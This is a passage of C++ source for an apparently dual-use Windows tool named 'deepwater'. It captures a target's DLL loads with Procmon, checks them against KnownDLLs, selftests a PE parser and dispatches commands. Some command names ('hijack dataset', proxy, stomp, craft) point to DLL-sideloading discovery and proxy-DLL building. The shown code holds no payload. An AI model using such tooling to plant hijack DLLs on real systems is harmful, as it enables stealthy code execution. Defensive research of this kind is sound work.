        fs::path dir = (n > 0 && n < MAX_PATH) ? fs::path(mod).parent_path()
                                               : fs::current_path();
        std::error_code ec;
        for (int up = 0; up < 5 && pm.empty(); ++up) {
            for (const char* name : {"Procmon64.exe", "Procmon.exe"}) {
                const fs::path cand = dir / "tools" / "sysinternals" / name;
                if (fs::is_regular_file(cand, ec)) { pm = cand.string(); break; }
            }
            const fs::path parent = dir.parent_path();
            if (parent == dir) break;
            dir = parent;
        }
    }
    std::error_code ec;
    if (pm.empty() || !fs::is_regular_file(pm, ec)) {
        std::fprintf(stderr,
                     "error: Procmon not found — expected tools/sysinternals/"
                     "Procmon64.exe beside deepwater, or pass --procmon <path>\n");
        return 1;
    }
    if (!fs::is_regular_file(target, ec)) {
        std::fprintf(stderr, "error: target '%s' not found\n", target.c_str());
        return 1;
    }

    fs::remove(out_pml, ec); // a stale backing file would confuse Procmon

    std::printf("capture        : %s\n", out_pml.c_str());
    std::printf("procmon        : %s\n", pm.c_str());

    // 1. start the capture (Procmon stays alive until /Terminate)
    HANDLE pm_h = nullptr;
    std::string perr;
    const std::wstring pm_args =
        L"/AcceptEula /Quiet /Minimized /BackingFile \"" + widen(out_pml) + L"\"";
    if (!start_bg(widen(pm), pm_args, pm_h, perr)) {
        std::fprintf(stderr, "error: starting Procmon: %s\n", perr.c_str());
        return 1;
    }
    if (!wait_for_file(out_pml, 10000)) {
        std::fprintf(stderr, "error: Procmon did not create %s within 10 s\n",
                     out_pml.c_str());
        TerminateProcess(pm_h, 1);
        CloseHandle(pm_h);
        return 1;
    }

    // 2. run the target under the capture
    std::string argline;
    for (const auto& t : targs) {
        if (t.find_first_of(" \t\"") != std::string::npos)
            argline += " \"" + t + "\"";
        else
            argline += " " + t;
    }
    std::printf("target         : %s%s\n", target.c_str(), argline.c_str());
    const size_t target_dir_end = target.find_last_of("\\/");
    const std::string target_cwd =
        target_dir_end == std::string::npos ? fs::current_path().string()
                                            : target.substr(0, target_dir_end);
    const RunResult rr = run_cmd(target, argline, target_cwd, {});

    // 3. stop the capture
    Sleep(750); // let the last events land
    const RunResult stop = run_cmd(pm, "/Terminate", "", {});
    WaitForSingleObject(pm_h, 15000);
    CloseHandle(pm_h);
    if (!stop.started)
        std::fprintf(stderr, "warning: Procmon /Terminate did not run: %s\n",
                     stop.error.c_str());

    if (!rr.started) {
        std::fprintf(stderr, "error: target: %s\n", rr.error.c_str());
        return 1;
    }
    std::printf("target exit    : %u\n", rr.exit_code);
    if (!rr.output.empty()) {
        // the target's own stdout/stderr, capped to the last 20 lines
        std::vector<std::string> lines;
        std::istringstream is(rr.output);
        std::string l;
        while (std::getline(is, l)) {
            if (!l.empty() && l.back() == '\r') l.pop_back();
            lines.push_back(l);
        }
        const size_t from = lines.size() > 20 ? lines.size() - 20 : 0;
        if (lines.size() > 20)
            std::printf("target output  : ... (%zu earlier lines)\n", from);
        for (size_t i = from; i < lines.size(); ++i)
            std::printf("  | %s\n", lines[i].c_str());
    }

    // 4. wait for Procmon to release the file, then classify
    const DWORD start_wait = GetTickCount();
    while (!file_released(out_pml) && GetTickCount() - start_wait < 10000) Sleep(100);
    if (!file_released(out_pml)) {
        std::fprintf(stderr,
                     "error: %s is still locked — Procmon may still be running\n",
                     out_pml.c_str());
        return 1;
    }

    if (classify) {
        PmLog log = load_procmon_pml(out_pml);
        if (!log.ok) {
            std::fprintf(stderr, "error: %s: %s\n", out_pml.c_str(), log.error.c_str());
            return 1;
        }
        std::string filter_note;
        if (!process.empty()) {
            const size_t total_before = log.rows_total;
            std::vector<std::string> names;
            const size_t kept = filter_log_to_process(log, process, &names);
            if (kept == 0) {
                std::fprintf(stderr, "error: no rows for process '%s' in %s\n",
                             process.c_str(), out_pml.c_str());
                std::fprintf(stderr, "processes in the capture:");
                for (size_t i = 0; i < names.size() && i < 15; ++i)
                    std::fprintf(stderr, " %s", names[i].c_str());
                if (names.size() > 15) std::fprintf(stderr, " ...");
                std::fprintf(stderr, "\n");
                return 1;
            }
            filter_note = process + " (" + std::to_string(kept) + " of " +
                          std::to_string(total_before) + " rows)";
        }
        const LoadReport rep = classify_loads(log, load_known_dlls());
        if (!rep.ok) {
            std::fprintf(stderr, "error: %s: %s\n", out_pml.c_str(), rep.error.c_str());
            return 1;
        }
        print_load_report("capture", out_pml, log, rep, false, filter_note);
    }
    std::printf("next           : deepwater trace \"%s\" --full\n", out_pml.c_str());
    return 0;
}

int cmd_selftest(const char* self_path) {
    using namespace deepwater;

    int failures = 0;
    auto check = [&](bool cond, const char* what) {
        if (!cond) {
            std::printf("FAIL  %s\n", what);
            ++failures;
        }
    };

    std::printf("selftest: %s\n", self_path);
    PeImage img = parse_pe_file(self_path);
    check(img.valid, "self parses");
    if (img.valid) {
        check(!img.sections.empty(), "sections present");
        check(img.machine == 0x8664 || img.machine == 0x014C, "machine known");
        check(img.section_alignment >= img.file_alignment, "alignment sane");
        check(!img.imports.empty(), "imports present");
        check(img.size_of_image >= img.size_of_headers, "image >= headers");
        if (!img.sections.empty()) {
            check(img.rva_to_offset(img.sections[0].virtual_address).has_value(),
                  "section0 rva resolves");
        }
    }

    {
        std::vector<uint8_t> empty;
        check(!parse_pe(std::move(empty)).valid, "reject empty input");
    }
    {
        std::vector<uint8_t> mz = { 'M', 'Z' };
        check(!parse_pe(std::move(mz)).valid, "reject truncated MZ");
    }

    std::printf(failures == 0 ? "selftest: PASS\n" : "selftest: %d FAILURES\n", failures);
    return failures == 0 ? 0 : 1;
}

} // namespace

int main(int argc, char** argv) {
    if (argc < 2) {
        print_usage();
        return 2;
    }
    const std::string cmd = argv[1];

    if (cmd == "version") {
        std::printf("%s\n", deepwater::kVersion);
        return 0;
    }
    if (cmd == "known") {
        const KnownDllSet set = load_known_dlls();
        if (argc >= 3) {
            const std::string name = argv[2];
            const bool known = is_known_dll(set, name);
            std::printf("%s: %s\n", name.c_str(),
                        known ? "KNOWN — loader short-circuits it, sideloading impossible"
                              : "not in KnownDLLs — application-directory search applies");
            return 0;
        }
        std::printf("KnownDLLs: %zu entries, source: %s\n", set.names.size(),
                    set.from_registry ? "registry" : "bundled snapshot (approximate)");
        for (const auto& n : set.notes) std::printf("note: %s\n", n.c_str());
        for (const auto& n : set.names) std::printf("  %s\n", n.c_str());
        return set.ok ? 0 : 1;
    }
    if (cmd == "selftest") {
        return cmd_selftest(argc >= 3 ? argv[2] : argv[0]);
    }
    if (cmd == "info" || cmd == "scan") {
        if (argc < 3) {
            print_usage();
            return 2;
        }
        const std::string target = argv[2];
        bool full = false;
        std::string dataset_opt;
        for (int i = 3; i < argc; ++i) {
            if (std::strcmp(argv[i], "--full") == 0) {
                full = true;
            } else if (std::strcmp(argv[i], "--dataset") == 0 && i + 1 < argc) {
                dataset_opt = argv[++i];
            }
        }

        // dataset: --dataset wins, else auto-discover, else run without it
        HijackDataset store;
        const HijackDataset* ds_ptr = setup_dataset(dataset_opt, store);

        if (cmd == "info") return cmd_info(target, full, ds_ptr);
        return cmd_scan(target, full, ds_ptr);
    }

    if (cmd == "trace") return cmd_trace(argc, argv);
    if (cmd == "dirs") {
        if (argc < 3) {
            print_usage();
            return 2;
        }
        std::vector<std::string> dirs;
        for (int i = 2; i < argc; ++i) dirs.push_back(argv[i]);
        return cmd_dirs(dirs);
    }
    if (cmd == "proxy") return cmd_proxy(argc, argv);
    if (cmd == "build") return cmd_build(argc, argv);
    if (cmd == "stomp") return cmd_stomp(argc, argv);
    if (cmd == "convert") return cmd_convert(argc, argv);
    if (cmd == "craft") return cmd_craft(argc, argv);
    if (cmd == "triage") return cmd_triage(argc, argv);
    if (cmd == "pair") return cmd_pair(argc, argv);
    if (cmd == "test") return cmd_test(argc, argv);
    if (cmd == "validate") return cmd_validate(argc, argv);
    if (cmd == "report") return cmd_report(argc, argv);
    if (cmd == "procmon") return cmd_procmon(argc, argv);

    print_usage();
    return 2;
}
